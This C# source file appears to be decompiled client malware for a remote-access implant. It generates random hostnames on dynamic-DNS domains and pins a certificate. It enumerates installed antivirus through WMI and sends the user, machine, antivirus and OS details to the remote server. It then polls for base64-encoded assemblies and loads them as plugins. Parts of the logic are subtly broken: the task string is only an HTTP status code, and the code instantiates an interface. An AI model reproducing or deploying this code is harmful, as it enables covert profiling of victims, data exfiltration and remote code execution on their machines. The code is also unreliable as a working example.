using System;
using System.Collections.Generic;
using System.Management;
using System.Net;
using System.Net.Security;
using System.Reflection;
using System.Security.Cryptography.X509Certificates;
using System.Threading;

namespace CvMega
{
    public interface Plugin
    {
        void Execute(string args);
    }
}

internal class Class1
{
    private static List<string> list_0 = new List<string> { "hopto.org", "3utilities.com", "bounceme.net", "ddnsking.com", "gotdns.ch", "freedynamicdns.org", "myftp.org", "webhop.me", "top", "cc" };
    private static List<string> list_1 = new List<string>
    {
        "vviukjdsjnj25i5",
            "wwuttenwgyui3s1",
            "vvuuunwwgyuigi2",
            "8jfdbwglwi6ns92",
            "vvu8ghu9oij25i4",
            "91kdy4fjnqtphj2",
            "z8hd74jqpxt19zq",
            "7xqmvqlqtn5sjr3",
            "3wljf82qhtyeqow",
            "0avxwqpqjtwkq21",
            "mqlw8tj29dlqt91",
            "xqpw71fnqtwe81v",
            "7nvweq9tqyweo91",
            "q9dpwljfqt9qh4v",
            "tyqwpnfqht82qlo",
            "vqpw74fqnzqtqe1",
            "kqpw8tj2qtph2l9",
            "2nvweq9uqywio91",
            "29dpwljuqt9ih4v",
            "2yqwpnfuht8iqlo",
            "2qpw74fskwl4qe1",
            "2nvweq9sk4l2o91",
            "29dpwljsel2h4tv",
            "2yqwpnfskfl2qlo",
            "2qpw74fskf22qe1",
            "2nvweq9sk4l2o91"
    };

    private static Mutex mutex_0;

    private static bool ValidateCert(object sender, X509Certificate cert, X509Chain chain, SslPolicyErrors errors)
    {
        return cert != null && cert.Subject == "CN=cvmegacorp";
    }

    private static string GetAntiVirus()
    {
        using (var searcher = new ManagementObjectSearcher("root\\SecurityCenter2", "SELECT * FROM AntiVirusProduct"))
        {
            foreach (ManagementObject obj in searcher.Get())
                return obj["displayName"].ToString();
        }
        return "None";
    }

    private static string smethod_0(string url)
    {
        var req = (HttpWebRequest)WebRequest.Create(url);
        req.UserAgent = "cvmega";
        using (var resp = (HttpWebResponse)req.GetResponse())
        {
            return resp.StatusCode.ToString();
        }
    }

    private static void GClass28_Run()
    {
        bool createdNew;
        mutex_0 = new Mutex(true, "cvmega_client_mutex", out createdNew);
        if (!createdNew) return;

        ServicePointManager.ServerCertificateValidationCallback = ValidateCert;
        Random random = new Random();
        string currentHost = null;

        for (;;)
        {
            while (currentHost == null)
            {
                try
                {
                    string text = "https://"
                        + Class1.list_1[random.Next(Class1.list_1.Count)]
                        + "."
                        + Class1.list_0[random.Next(Class1.list_0.Count)];
                    smethod_0(text);
                    string reg = "cmd=connect&hwid=1234&priv=Admin&user=" + Environment.UserName + "@" + Environment.MachineName
                        + "&av=" + GetAntiVirus() + "&win=" + Environment.OSVersion + "&ver=1.0&wid=worker1";
                    smethod_0(text + "/?" + reg);
                    currentHost = text;
                }
                catch
                {
                }
            }

            try
            {
                string task = smethod_0(currentHost + "/poll");
                if (task.StartsWith("plugin:"))
                {
                    Assembly asm = Assembly.Load(Convert.FromBase64String(task.Substring(7)));
                    Type t = asm.GetType("CvMega.Plugin");
                    Activator.CreateInstance(t);
                }
                Thread.Sleep(60000);
            }
            catch (WebException ex)
            {
                if (ex.Status == WebExceptionStatus.NameResolutionFailure
                    || ex.Status == WebExceptionStatus.ConnectFailure
                    || ex.Status == WebExceptionStatus.SecureChannelFailure
                    || ex.Status == WebExceptionStatus.Timeout)
                {
                    currentHost = null;
                }
            }
        }
    }

    public static void Main()
    {
        GClass28_Run();
    }
}
